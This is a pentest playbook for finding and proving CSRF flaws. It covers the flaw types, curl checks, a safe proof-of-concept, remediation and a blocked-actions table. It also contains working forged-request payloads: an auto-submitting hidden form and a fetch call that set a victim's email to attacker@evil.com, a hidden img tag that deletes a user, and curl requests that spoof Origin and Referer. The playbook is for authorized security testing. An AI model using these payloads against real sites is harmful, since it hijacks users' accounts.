# Cross-Site Request Forgery (CSRF) — Playbook

## Vulnerability Description

**OWASP:** A01:2021 — Broken Access Control
**CWE:** CWE-352 (Cross-Site Request Forgery)

CSRF occurs when an application allows an attacker to trick a victim's browser into making unintended requests to an authenticated application. If the application relies solely on cookies (or other browser-automated credentials) for authentication and has no anti-CSRF controls, any external site can forge state-changing requests on behalf of authenticated users.
---

## Types

| Type | Description | Indicators |
|------|-------------|------------|
| **No CSRF Token** | State-changing endpoints accept requests without any anti-CSRF token | POST/PUT/DELETE on session endpoints without `csrf`/`_token`/`nonce` |
| **Predictable Token** | CSRF token is derived from predictable values (timestamp, user ID, hash of email) | Token reuses patterns: base64(time), MD5(username) |
| **Token Not Validated** | Token is sent but server doesn't verify it | Changing token to arbitrary value still succeeds |
| **Same-Site Cookie Bypass** | `SameSite` cookies set to `None` (no protection) or app works with `GET` requests | `SameSite=None; Secure` or state-changing `GET` endpoints |
| **Origin/Referer Bypass** | CSRF protection relies on Origin/Referer headers which can be spoofed | Empty origin works, or regex bypass via crafted subdomain |
| **Login CSRF** | Attacker forces victim to log in as attacker-controlled account | Login form lacks CSRF token — attacker can bind victim's session |

---

## Detection

### Check for CSRF Tokens

```bash
# 1. Inspect state-changing endpoints for CSRF tokens
# Look for headers: X-CSRF-Token, X-CSRF-TOKEN, X-XSRF-Token, CSRF-Token
# Look for body params: _csrf, _token, csrf_token, authenticity_token
# Look for cookies: XSRF-TOKEN, csrf-token

# 2. Check if the token changes per request
# First request
curl -s -c "$ENG_DIR/evidence/exploitation/csrf-cookies.txt" "https://target.com/profile" | grep -oE '(csrf|_token)[^"]*"[^"]*"' | head -5
# Second request — compare tokens
curl -s -b "$ENG_DIR/evidence/exploitation/csrf-cookies.txt" -c "$ENG_DIR/evidence/exploitation/csrf-cookies2.txt" "https://target.com/profile" | grep -oE '(csrf|_token)[^"]*"[^"]*"'

# 3. Try submitting a request without tokens
curl -X POST "https://target.com/api/user/update" \
  -H "Content-Type: application/json" \
  -H "Cookie: session=..." \
  -d '{"username":"test"}'
# If it works → CSRF token is either missing or not validated
```

### Origin / Referer Check

```bash
# 1. Send request with modified Origin header
curl -X POST "https://target.com/api/user/update" \
  -H "Content-Type: application/json" \
  -H "Cookie: session=..." \
  -H "Origin: https://evil.com" \
  -d '{"username":"test"}'

# 2. Send request with no Origin header
curl -X POST "https://target.com/api/user/update" \
  -H "Content-Type: application/json" \
  -H "Cookie: session=..." \
  -H "Origin:" \
  -d '{"username":"test"}'

# 3. Send request with modified Referer header
curl -X POST "https://target.com/api/user/update" \
  -H "Content-Type: application/json" \
  -H "Cookie: session=..." \
  -H "Referer: https://evil.com/attack" \
  -d '{"username":"test"}'

# 4. Try referer bypass via regex evasion
curl -X POST "https://target.com/api/user/update" \
  -H "Content-Type: application/json" \
  -H "Cookie: session=..." \
  -H "Referer: https://target.com.evil.com/attack" \
  -d '{"username":"test"}'
# If this works, the Origin/Referer check regex is flawed
```

### GET-based State Change

```bash
# Check if state-changing operations can be triggered via GET
# (CSRF via <img> tag — no JavaScript required)
curl -v "https://target.com/api/user/delete?userId=123"
curl -v "https://target.com/logout"
curl -v "https://target.com/order/cancel?id=456"
```

### Same-Site Cookie Analysis

```bash
# Check the Set-Cookie header of login response
curl -sI -X POST "https://target.com/rest/user/login" \
  -H "Content-Type: application/json" \
  -d '{"email":"test@test.com","password":"test"}' \
  | grep -i "set-cookie"

# SameSite=None is vulnerable to CSRF from any site
# SameSite=Lax is vulnerable to GET-based CSRF after user interaction
# SameSite=Strict is most protective but can break legitimate cross-site flows
```

---

## CSRF Payload Construction

### HTML Form (No JS Needed)

```html
<html>
  <body>
    <form action="https://target.com/api/user/update" method="POST">
      <input type="hidden" name="email" value="attacker@evil.com" />
      <input type="hidden" name="username" value="pwned" />
      <input type="submit" value="Click me!" />
    </form>
    <script>document.forms[0].submit();</script>
  </body>
</html>
```

### XMLHttpRequest (JS Required)

```html
<script>
  fetch('https://target.com/api/user/update', {
    method: 'POST',
    credentials: 'include',
    headers: {'Content-Type': 'application/json'},
    body: JSON.stringify({email: 'attacker@evil.com'})
  });
</script>
```

### GET-based CSRF (No JS, No User Interaction)

```html
<img src="https://target.com/api/user/delete?userId=123" style="display:none" />
```

---

## Safe Proof of Concept

```bash
# Safe: Show POST works without custom headers/tokens (demonstrate lack of CSRF protection)
# Use a test account — do not modify real user data

# Step 1: Log in as test user
TOKEN=$(curl -s -X POST "https://target.com/rest/user/login" \
  -H "Content-Type: application/json" \
  -d '{"email":"test@test.com","password":"test"}' | jq -r '.authentication.token')

# Step 2: Modify own username without CSRF token (only session cookie)
curl -X PUT "https://target.com/api/Users/1" \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"username":"csrf-poc-$(date +%s)"}'
# If this succeeds without a CSRF token → vulnerability confirmed

# Step 3: Revert the change
curl -X PUT "https://target.com/api/Users/1" \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"username":"test"}'
```

**Safe PoC rules:**
- Only modify test accounts you control
- Revert all changes after demonstrating the flaw
- Never craft a CSRF exploit that would affect other users
- Do not deploy the PoC on a public server or share it without context

---

## Evidence

```
**Vulnerability:** Cross-Site Request Forgery (CSRF)
**URL:** https://target.com/api/user/update
**Method:** PUT
**Auth:** Session cookie + Bearer token

**HTTP Request (without CSRF token):**
  PUT /api/user/update HTTP/1.1
  Host: target.com
  Content-Type: application/json
  Cookie: session=abc123
  Authorization: Bearer eyJhbG...

  {"username":"csrf-poc-12345"}

**HTTP Response:**
  HTTP/1.1 200 OK
  {"status":"success","data":{"username":"csrf-poc-12345"}}

**Proof:** Request succeeded without X-CSRF-Token header or _csrf parameter.
**Remediation:** Implement anti-CSRF tokens for all state-changing endpoints.
```

## Evidence to Save

- Tool output → `$ENG_DIR/evidence/exploitation/csrf/<finding>.*`
- Screenshots (if applicable) → `$ENG_DIR/evidence/exploitation/screenshots/`
- Request/response pairs → `$ENG_DIR/evidence/exploitation/http/`

---

## Remediation

| Measure | Description |
|---------|-------------|
| **Anti-CSRF tokens** | Include a unique, unpredictable, server-validated token in every state-changing form/request |
| **SameSite cookies** | Set `SameSite=Lax` or `Strict` on session cookies |
| **Origin/Referer validation** | Verify Origin header against a whitelist of trusted origins |
| **Custom request headers** | Require `X-Requested-With: XMLHttpRequest` (prevents simple `<form>` CSRF) |
| **Double-submit cookie pattern** | Send same random value in cookie and request header — server compares them |
| **Re-authentication for sensitive actions** | Require password confirmation or 2FA for email changes, password resets, high-value transactions |
|| **GET requests should never change state** | Enforce idempotency — GET = read only |

## Stop Conditions
- Generic baseline — see `skills/pentest/references/shared-safety.md` §Generic Stop Conditions (pause on unexpected behavior, scope breach, or WAF/IDS trip).

## Blocked Actions

| Action | Risk |
|--------|------|
| **Crafting CSRF payloads targeting real users** | Unauthorized state changes on real accounts |
| **Deploying live CSRF exploits** | Could compromise other testers or real users |
| **Using CSRF for privilege escalation beyond proof** | Unauthorized access / data modification |

---
